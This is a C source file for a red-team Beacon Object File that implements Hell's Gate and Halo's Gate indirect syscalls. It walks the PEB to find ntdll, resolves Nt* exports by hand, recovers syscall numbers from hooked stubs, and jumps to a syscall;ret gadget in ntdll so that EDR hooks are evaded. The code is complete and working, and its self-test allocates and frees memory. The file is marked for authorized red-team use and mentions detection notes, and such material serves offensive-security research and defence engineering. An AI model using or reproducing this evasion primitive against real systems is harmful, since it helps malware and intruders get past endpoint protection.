/* hell.c — ADV-3 indirect-syscall BOF (Hell's Gate + Halo's Gate).
 *
 * Demonstrates a reusable indirect-syscall primitive with no Win32 imports:
 *
 *   1. get_ntdll_base()  — walk PEB->Ldr (GS:[0x60]) to ntdll.dll's base.
 *   2. get_export()      — parse ntdll's export directory to resolve an Nt* stub
 *                          address by name (no GetProcAddress).
 *   3. resolve()         — Hell's Gate: read the service number (SSN) straight
 *                          from the clean stub prologue `4C 8B D1 B8 <ssn>`. If
 *                          the stub is hooked (prologue altered / starts with a
 *                          jmp), fall back to Halo's Gate: read the SSN of a
 *                          neighbouring unhooked stub (0x20-byte stride) and add/
 *                          subtract the index — syscalls are numbered in memory
 *                          order. Also locates a `syscall;ret` (0F 05 C3) gadget
 *                          inside the clean stub.
 *   4. do_syscall()      — a naked trampoline (module asm) that sets EAX = SSN,
 *                          R10 = RCX, then JMPs to the ntdll gadget. The `syscall`
 *                          instruction therefore executes from ntdll and the
 *                          on-stack return address points into ntdll — an
 *                          *indirect* syscall (vs a "direct" syscall executed from
 *                          our own unbacked RWX region, which EDRs flag).
 *
 * Self-test: allocate a page via indirect NtAllocateVirtualMemory, write+read a
 * sentinel, then free it via NtFreeVirtualMemory, reporting each NTSTATUS. This
 * round-trips the whole primitive (on a real x64 host).
 *
 * Windows-x64 only. AUTHORIZED RED-TEAM USE ONLY. Detection: README.md.
 */
#include "bofdefs.h"

#ifdef _WIN32

/* --- Per-call trampoline inputs (see bofdefs.h). Non-zero => .data, not .bss. */
u32 g_ssn    = 1;
u64 g_gadget = 1;

/* Naked indirect-syscall trampoline. Reads SSN from g_ssn and jumps to the ntdll
 * `syscall;ret` gadget in g_gadget without touching RSP, so RCX/RDX/R8/R9 and any
 * stack args survive exactly as the C caller placed them; the gadget's own `ret`
 * returns to the C caller with the NTSTATUS in EAX. RCX/R10/R11/RAX are volatile
 * per the Win64 ABI, so clobbering them needs no save/restore. */
__asm__(
    ".text\n"
    ".globl do_syscall\n"
    "do_syscall:\n"
    "    movq  %rcx, %r10\n"          /* syscall arg1 lives in r10, not rcx */
    "    movl  g_ssn(%rip), %eax\n"   /* eax = service number (zero-extends) */
    "    jmpq  *g_gadget(%rip)\n"     /* -> ntdll: syscall ; ret            */
);

/* Read the PEB from the TEB (GS:[0x60]) on the current thread. */
static u64 read_peb(void) {
    u64 peb;
    __asm__ volatile ("movq %%gs:0x60, %0" : "=r"(peb));
    return peb;
}

/* Case-insensitive compare of a UTF-16 module name against an ASCII literal.
 * n = number of UTF-16 code units in `w`. */
static int wname_eq(const u16 *w, int n, const char *ascii) {
    int i = 0;
    for (; i < n && ascii[i]; i++) {
        u16 a = w[i];
        char b = ascii[i];
        if (a >= 'A' && a <= 'Z') a = (u16)(a + 32);
        if (b >= 'A' && b <= 'Z') b = (char)(b + 32);
        if (a != (u16)b) return 0;
    }
    return (ascii[i] == 0) && (i == n || w[i] == 0);
}

static int str_eq(const char *a, const char *b) {
    while (*a && *a == *b) { a++; b++; }
    return *a == *b;
}

/* Walk PEB->Ldr->InLoadOrderModuleList and return ntdll.dll's DllBase. */
static u64 get_ntdll_base(void) {
    u64 peb = read_peb();
    if (!peb) return 0;
    u64 ldr = *(u64 *)(peb + 0x18);           /* PEB->Ldr */
    if (!ldr) return 0;
    u64 head = ldr + 0x10;                     /* InLoadOrderModuleList head */
    for (u64 cur = *(u64 *)head; cur && cur != head; cur = *(u64 *)cur) {
        u64 base   = *(u64 *)(cur + 0x30);     /* LDR_DATA_TABLE_ENTRY.DllBase */
        u16 nameLn = *(u16 *)(cur + 0x58);     /* BaseDllName.Length (bytes)   */
        u16 *nameB = *(u16 **)(cur + 0x60);    /* BaseDllName.Buffer           */
        if (base && nameB && wname_eq(nameB, nameLn / 2, "ntdll.dll"))
            return base;
    }
    return 0;
}

/* Resolve an export address by name via ntdll's export directory. */
static u64 get_export(u64 base, const char *name) {
    u32 e_lfanew  = *(u32 *)(base + 0x3c);
    u64 nt        = base + e_lfanew;
    u32 exportRva = *(u32 *)(nt + 0x88);       /* OptionalHeader.DataDirectory[0].VA */
    if (!exportRva) return 0;
    u64 exp       = base + exportRva;
    u32 nNames    = *(u32 *)(exp + 0x18);      /* NumberOfNames        */
    u32 rvaFuncs  = *(u32 *)(exp + 0x1c);      /* AddressOfFunctions   */
    u32 rvaNames  = *(u32 *)(exp + 0x20);      /* AddressOfNames       */
    u32 rvaOrds   = *(u32 *)(exp + 0x24);      /* AddressOfNameOrdinals*/
    u32 *funcs    = (u32 *)(base + rvaFuncs);
    u32 *names    = (u32 *)(base + rvaNames);
    u16 *ords     = (u16 *)(base + rvaOrds);
    for (u32 i = 0; i < nNames; i++) {
        const char *fname = (const char *)(base + names[i]);
        if (str_eq(fname, name)) {
            u16 ord = ords[i];
            return base + funcs[ord];
        }
    }
    return 0;
}

/* A clean x64 Nt* stub begins: 4C 8B D1  B8 <ssn:u32>  (mov r10,rcx; mov eax,ssn). */
static int stub_is_clean(u64 stub) {
    const u8 *b = (const u8 *)stub;
    return b[0] == 0x4C && b[1] == 0x8B && b[2] == 0xD1 && b[3] == 0xB8;
}
static u32 stub_ssn(u64 stub) { return *(u32 *)(stub + 4); }

/* Locate a `syscall; ret` (0F 05 C3) gadget inside a clean stub. */
static u64 find_gadget(u64 cleanStub) {
    const u8 *b = (const u8 *)cleanStub;
    for (int i = 0; i < 0x40; i++)
        if (b[i] == 0x0F && b[i + 1] == 0x05 && b[i + 2] == 0xC3)
            return cleanStub + i;
    return 0;
}

typedef struct { u32 ssn; u64 gadget; int ok; int hooked; } sysresolve;

/* Hell's Gate with Halo's Gate fallback. */
static sysresolve resolve(u64 stub) {
    sysresolve r = { 0, 0, 0, 0 };
    if (!stub) return r;

    if (stub_is_clean(stub)) {
        r.ssn    = stub_ssn(stub);
        r.gadget = find_gadget(stub);
        r.ok     = (r.gadget != 0);
        return r;
    }

    /* Hooked: walk neighbours at +/- N * 0x20 for a clean stub. */
    r.hooked = 1;
    for (int d = 1; d <= 32; d++) {
        u64 down = stub + (u64)d * 0x20;       /* higher addr -> ssn + d */
        u64 up   = stub - (u64)d * 0x20;       /* lower  addr -> ssn - d */
        if (stub_is_clean(down)) {
            r.ssn    = stub_ssn(down) - (u32)d;
            r.gadget = find_gadget(down);
            r.ok     = (r.gadget != 0);
            return r;
        }
        if (stub_is_clean(up)) {
            r.ssn    = stub_ssn(up) + (u32)d;
            r.gadget = find_gadget(up);
            r.ok     = (r.gadget != 0);
            return r;
        }
    }
    return r;
}

/* Run one indirect syscall with the resolved SSN + gadget. */
static long syscall_invoke(sysresolve r, u64 a1, u64 a2, u64 a3,
                           u64 a4, u64 a5, u64 a6) {
    g_ssn    = r.ssn;
    g_gadget = r.gadget;
    return do_syscall(a1, a2, a3, a4, a5, a6);
}

void go(char *args, int len) {
    (void)args; (void)len;

    u64 ntdll = get_ntdll_base();
    if (!ntdll) { BeaconPrintf(CALLBACK_ERROR, "ntdll base not found via PEB"); return; }

    u64 pAlloc = get_export(ntdll, "NtAllocateVirtualMemory");
    u64 pFree  = get_export(ntdll, "NtFreeVirtualMemory");
    if (!pAlloc || !pFree) {
        BeaconPrintf(CALLBACK_ERROR, "export resolution failed (alloc=%p free=%p)",
                     (void *)pAlloc, (void *)pFree);
        return;
    }

    sysresolve rAlloc = resolve(pAlloc);
    sysresolve rFree  = resolve(pFree);
    if (!rAlloc.ok || !rFree.ok) {
        BeaconPrintf(CALLBACK_ERROR, "SSN/gadget resolution failed (alloc.ok=%d free.ok=%d)",
                     rAlloc.ok, rFree.ok);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
        "resolved: NtAllocateVirtualMemory ssn=0x%x hooked=%d | NtFreeVirtualMemory ssn=0x%x hooked=%d | gadget=%p",
        rAlloc.ssn, rAlloc.hooked, rFree.ssn, rFree.hooked, (void *)rAlloc.gadget);

    /* Round-trip: NtAllocateVirtualMemory(-1, &base, 0, &size, MEM_*, PAGE_RW). */
    u64 base = 0, size = 0x1000;
    long st = syscall_invoke(rAlloc, NT_CURRENT_PROCESS, (u64)&base, 0, (u64)&size,
                             MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (st != 0 || !base) {
        BeaconPrintf(CALLBACK_ERROR, "indirect NtAllocateVirtualMemory failed status=0x%lx", (unsigned long)st);
        return;
    }

    /* Prove the page is usable, then release it. */
    volatile u32 *p = (volatile u32 *)base;
    *p = 0x5AFED00D;
    u32 readback = *p;

    u64 freeSize = 0;                              /* MEM_RELEASE requires size 0 */
    long stf = syscall_invoke(rFree, NT_CURRENT_PROCESS, (u64)&base, (u64)&freeSize, MEM_RELEASE, 0, 0);

    BeaconPrintf(CALLBACK_OUTPUT,
        "indirect syscall round-trip OK: alloc=%p status=0x%lx readback=0x%x free_status=0x%lx",
        (void *)base, (unsigned long)st, readback, (unsigned long)stf);
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
